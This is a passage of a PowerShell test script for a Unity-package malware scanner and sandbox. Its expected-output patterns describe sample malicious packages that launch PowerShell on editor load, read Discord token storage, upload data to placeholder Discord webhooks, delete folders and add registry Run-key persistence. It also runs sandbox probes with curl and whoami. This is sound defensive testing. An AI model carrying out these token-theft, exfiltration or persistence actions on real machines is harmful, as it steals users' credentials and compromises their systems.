Stop-Job $srv -ErrorAction SilentlyContinue; Remove-Job $srv -Force -ErrorAction SilentlyContinue
# filter: drop Helper.dll and check it is gone, the rest still readable
$helperGuid = ((& $cli scan $evilPkg) | Select-String 'Helper.dll\s+<\w+.*> (\w+)').Matches[0].Groups[1].Value
$filtered = Join-Path $out 'evil-filtered.unitypackage'
& $cli filter $evilPkg $filtered $helperGuid | Out-Null
$ft = (& $cli scan $filtered) -join "`n"
if ($ft -match 'Plugins/Helper.dll\s+<') { Write-Host 'FAIL filter kept Helper.dll'; $fail++ }
if ($ft -notmatch 'ShaderSetup.cs') { Write-Host 'FAIL filter lost ShaderSetup.cs'; $fail++ }
if ($ft -match '\{pkg\.structure\}') { Write-Host 'FAIL filter output looks like a structure trick'; $fail++ }

# no ordinary package may look like a structure trick
foreach ($t in Get-ChildItem $out -Filter '*.txt' | Where-Object { $_.Name -notlike 'tar-*' -or $_.Name -like 'tar-*-filtered*' }) {
    if (Select-String -Path $t.FullName -Pattern '{pkg.structure}' -SimpleMatch -Quiet) { Write-Host "FAIL $($t.Name): pkg.structure on an ordinary package"; $fail++ }
}

# languages: every Korean string has a Japanese translation, and a Japanese scan shows no Korean in finding text
$rp = & $cli rule-pairs
if ($LASTEXITCODE -ne 0) { Write-Host "FAIL $($rp -join ' | ')"; $fail++ }
$lc = & $cli loc-check (Join-Path $root 'Packages/dev.rerac.haetae')
if ($LASTEXITCODE -ne 0) { Write-Host "FAIL $($lc -join ' | ')"; $fail++ }
$env:HAETAE_LANG = 'ja'
foreach ($pkg in $evilPkg, $updPkg, $dropPkg, $vpmEvil, $vpmDup, 'vcc') {
    $jt = if ($pkg -eq 'vcc') { & $cli vcc $vccDir --seen $seen } else { & $cli scan $pkg }
    $bad = $jt | Where-Object { $_ -match '^\s*(\{|\[pkg\])' -and $_ -match '[가-힣]' }
    if ($bad) { Write-Host "FAIL ja scan has Korean: $($bad | Select-Object -First 2)"; $fail++ }
}
$env:HAETAE_LANG = 'ko'

# robustness: garbage and truncated input must not crash
[IO.File]::WriteAllBytes((Join-Path $out 'garbage.unitypackage'), [byte[]](1..200))
$b = [IO.File]::ReadAllBytes($evilPkg); [IO.File]::WriteAllBytes((Join-Path $out 'truncated.unitypackage'), $b[0..([int]($b.Length / 2))])
foreach ($n in 'garbage', 'truncated') {
    $t = (& $cli scan (Join-Path $out "$n.unitypackage")) -join "`n"
    if ($t -notmatch '\{pkg.broken\}|pkg.broken|: High') { Write-Host "FAIL $n not reported as broken: $t"; $fail++ }
}

# dynamic analysis: really runs inside the sandbox and must catch what the static check can't see
if ($env:HAETAE_SKIP_DYNAMIC -ne '1') {
    # runs that compile with the Unity editor's own tools; a machine without Unity (CI) says so and does the rest
    if ($env:HAETAE_NO_UNITY -ne '1') {
    function ExpectRun($pkg, [string[]]$must, [string[]]$absent = @()) {
        $text = (& $cli run $pkg --runner (Join-Path $root 'Packages/dev.rerac.haetae/Runner~') 2>$null) -join "`n"
        $name = Split-Path $pkg -Leaf
        Set-Content -Encoding utf8 (Join-Path $out ($name + '.run.txt')) $text
        if ($text -notmatch 'contained=True finished=True') { Write-Host "FAIL run $name did not finish contained: $(($text -split "`n")[0..2] -join ' | ')"; $script:fail++ }
        foreach ($r in $must) { if ($text -notmatch $r) { Write-Host "FAIL run $name missing /$r/"; $script:fail++ } }
        foreach ($r in $absent) { if ($text -match $r) { Write-Host "FAIL run $name should not match /$r/"; $script:fail++ } }
    }
    ExpectRun $dropPkg @(
        'ENTRY  자동 실행 \(\[InitializeOnLoad\]\)  CuteShader\.Setup',
        'ENTRY  등록된 콜백',
        'PAYLOAD',
        'reflect:System\.Diagnostics\.Process::Start',
        'CALL/emulated  System\.Diagnostics\.Process::Start  \[powershell\.exe, -NoProfile',
        'discord\\Local Storage\\leveldb',
        'WebClient::UploadString  \[null, http://127\.0\.0\.1:9/haetae-test',
        'ENTRY  메뉴를 눌렀을 때: Tools/CuteShader/Clean Cache',
        'Directory::Delete',
        '\{run\.payload\}', '\{run\.process\}', '\{run\.network\}', '\{run\.exfil\}', '\{run\.delete\}',
        'Setup\.cs  <Script.*\n(.*\n)*?.*\{run\.process\}')
    ExpectRun $evilPkg @('\{run\.exfil\}', 'UploadString  \[null, https://discord\.com/api/webhooks/0000') @('EXC .*-> Assets/FreeShader/Plugins/Helper\.dll')
    ExpectRun $updPkg @('UnityWebRequest') @('\{run\.(process|exfil|payload)\}')
    ExpectRun $cleanPkg @('실행해 볼 코드가|entries=0') @('\{run\.')
    # missing libraries: said plainly, no garbled compiler text
    ExpectRun $udonPkg @('이 프로젝트에 없는 라이브러리를 씀: UdonSharp', '이 프로젝트에 없는 라이브러리를 씀: UnityEngine\.UI', '이 프로젝트에 없는 라이브러리\(UdonSharp, UnityEngine\.UI\)') @([char]0xFFFD)
    $bt = (& $cli run $bestPkg --runner (Join-Path $root 'Packages/dev.rerac.haetae/Runner~') --ref $fakeBest 2>$null) -join "`n"
    Set-Content -Encoding utf8 (Join-Path $out 'besthttp.unitypackage.run.txt') $bt
    foreach ($r in 'BestHTTP\.HTTPRequest::\.ctor  \[https://example\.invalid/besthttp-test', 'BestHTTP\.HTTPRequest::Send', '\{run\.network\}') { if ($bt -notmatch $r) { Write-Host "FAIL run besthttp missing /$r/"; $fail++ } }
    if ($bt -match 'must never run') { Write-Host 'FAIL run besthttp: the real BestHTTP code ran'; $fail++ }
    ExpectRun $licPkg @('Microsoft\.Win32\.RegistryKey::CreateSubKey  \[.*Software\\NiceShop\\CoolTool', '\{run\.registry\} \[High') @('\{run\.registry\.system\}')
    ExpectRun $perPkg @('CurrentVersion\\Run', '\{run\.registry\.system\} \[High', '\{run\.write\.startup\} \[High')
    ExpectRun $vpmGood @('ENTRY  자동 실행 \(\[InitializeOnLoad\]\)  Hello', 'hello from vpm') @('\{run\.(process|network|exfil|payload)\}')
    ExpectRun $vpmEvil @('UploadString  \[null, https://discord\.com/api/webhooks/0000/vpm', '\{run\.exfil\}')
    $env:HAETAE_LANG = 'ja'
    $jr =(& $cli run $dropPkg --runner (Join-Path $root 'Packages/dev.rerac.haetae/Runner~') 2>$null) -join "`n"
    if ($jr -notmatch 'ENTRY  自動実行（\[InitializeOnLoad\]）' -or $jr -notmatch '実行時: 別のプログラムを起動しようとした') { Write-Host 'FAIL ja dynamic run not in Japanese'; $fail++ }
    $env:HAETAE_LANG = 'ko'

    # --- Haetae itself must not become an attack path ---
    ExpectRun $hostilePkg @('\{run\.tamper\}') @('ENTRY  fake')
    $hit = Get-ChildItem ([IO.Path]::GetTempPath()), (Split-Path ([IO.Path]::GetTempPath()) -Parent), $env:LOCALAPPDATA -Filter 'haetae-escape-*' -ErrorAction SilentlyContinue
    if ($hit) { Write-Host "FAIL file escaped the work folder: $($hit.FullName)"; $fail++; $hit | Remove-Item -Force }
    $sw = [Diagnostics.Stopwatch]::StartNew()
    $ft = (& $cli run $floodPkg --runner (Join-Path $root 'Packages/dev.rerac.haetae/Runner~') 2>$null) -join "`n"
    if ($sw.Elapsed.TotalSeconds -gt 90 -or $ft -notmatch '\{run\.tamper\}') { Write-Host "FAIL flood not contained ($([int]$sw.Elapsed.TotalSeconds)s): $(($ft -split "`n")[0])"; $fail++ }
    } else { Write-Host 'SKIP runs that need a Unity install (HAETAE_NO_UNITY=1): the sandbox checks below still run' }
    $sd = & $cli safedelete-test (Join-Path $out 'safedelete')
    if ($sd -ne 'safedelete ok') { Write-Host "FAIL $sd"; $fail++ }
    # sandbox itself: no network, no child processes, no personal folders
    $env:HAETAE_ENV = 'LOCALAPPDATA'
    $net = (& $cli sbtest 1 "$env:SystemRoot\System32\curl.exe" -s -m 5 -o NUL -w "code=%{http_code}" https://example.com) -join ' '
    if ($net -notmatch 'code=000') { Write-Host "FAIL sandbox reached the network: $net"; $fail++ }
    $child = (& $cli sbtest 1 "$env:SystemRoot\System32\cmd.exe" /c "$env:SystemRoot\System32\whoami.exe & echo child-ran") -join ' '
    if ($child -match "\\$env:USERNAME|child-ran.*\\") { Write-Host "FAIL sandbox started a child process: $child"; $fail++ }
    $docs = (& $cli sbtest 1 "$env:SystemRoot\System32\cmd.exe" /c "dir /b `"$env:USERPROFILE\Documents`" >nul 2>&1 && echo DOCS-READABLE || echo DOCS-DENIED") -join ' '
    if ($docs -notmatch 'DOCS-DENIED') { Write-Host "FAIL sandbox could read Documents: $docs"; $fail++ }
    $env:HAETAE_ENV = ''
}

if ($fail -eq 0) { Write-Host 'ALL PASS' } else { Write-Host "$fail failure(s)"; exit 1 }
